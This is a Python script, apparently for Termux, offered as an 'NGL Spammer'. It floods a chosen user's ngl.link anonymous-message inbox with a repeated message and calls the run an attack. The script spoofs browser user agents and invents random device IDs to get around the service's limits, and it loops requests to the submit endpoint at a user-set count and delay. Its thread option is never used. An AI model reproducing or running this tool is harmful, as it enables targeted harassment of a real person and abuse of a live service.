import requests
import random
import time
import json

print("=== NGL Spammer for Termux ===")
print("Spam Sampai Mampus NGL Nya😹😈\n")
print("Developer: @RianModss\n")

# Configuration
ngl_username = input("Enter NGL username (without @): ").strip()
message = input("Enter message to spam: ").strip()
message_count = int(input("Enter number of messages to send: "))
delay = float(input("Enter delay between messages (seconds): "))
thread_count = int(input("Enter number of threads (1-10 recommended): "))

# NGL API endpoint
NGL_URL = "https://ngl.link/api/submit"
WEB_URL = f"https://ngl.link/{ngl_username}"

# Common device identifiers for headers
DEVICES = [
    "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36",
    "Mozilla/5.0 (Linux; Android 11; Pixel 5) AppleWebKit/537.36",
    "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
]

def generate_random_string(length):
    """Generate random string for device ID"""
    letters = 'abcdefghijklmnopqrstuvwxyz0123456789'
    return ''.join(random.choice(letters) for i in range(length))

def send_ngl_message(attempt_num):
    try:
        # Generate random headers
        user_agent = random.choice(DEVICES)
        
        headers = {
            'User-Agent': user_agent,
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.5',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': 'https://ngl.link',
            'Referer': f'https://ngl.link/{ngl_username}',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-origin'
        }
        
        # Prepare payload - FIXED THE SYNTAX ERROR HERE
        payload = {
            'username': ngl_username,
            'question': message,
            'deviceId': f'device_{random.randint(10000, 99999)}',  # FIXED THIS LINE
            'gameSlug': '',
            'referrer': ''
        }
        
        # Send request
        response = requests.post(
            NGL_URL,
            data=payload,
            headers=headers,
            timeout=10
        )
        
        if response.status_code == 200:
            print(f"✓ Message {attempt_num} sent successfully!")
            return True
        else:
            print(f"✗ Message {attempt_num} failed - Status: {response.status_code}")
            return False
            
    except Exception as e:
        print(f"✗ Message {attempt_num} error: {str(e)}")
        return False

def spam_worker(worker_id, total_messages):
    messages_sent = 0
    for i in range(total_messages):
        attempt_num = worker_id * total_messages + i + 1
        if send_ngl_message(attempt_num):
            messages_sent += 1
        time.sleep(delay)
    return messages_sent

def main():
    print(f"\nStarting NGL spam attack...")
    print(f"Target: {ngl_username}")
    print(f"Message: {message}")
    print(f"Total messages: {message_count}")
    print(f"Threads: {thread_count}")
    print(f"Delay: {delay}s")
    print("-" * 50)
    
    # For single thread (simpler version)
    successful_messages = 0
    for i in range(message_count):
        if send_ngl_message(i + 1):
            successful_messages += 1
        time.sleep(delay)
    
    print("-" * 50)
    print(f"Attack completed!")
    print(f"Successfully sent: {successful_messages}/{message_count} messages")
    print(f"Success rate: {(successful_messages/message_count)*100:.1f}%")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\nAttack stopped by user!")
    except Exception as e:
        print(f"\nUnexpected error: {e}")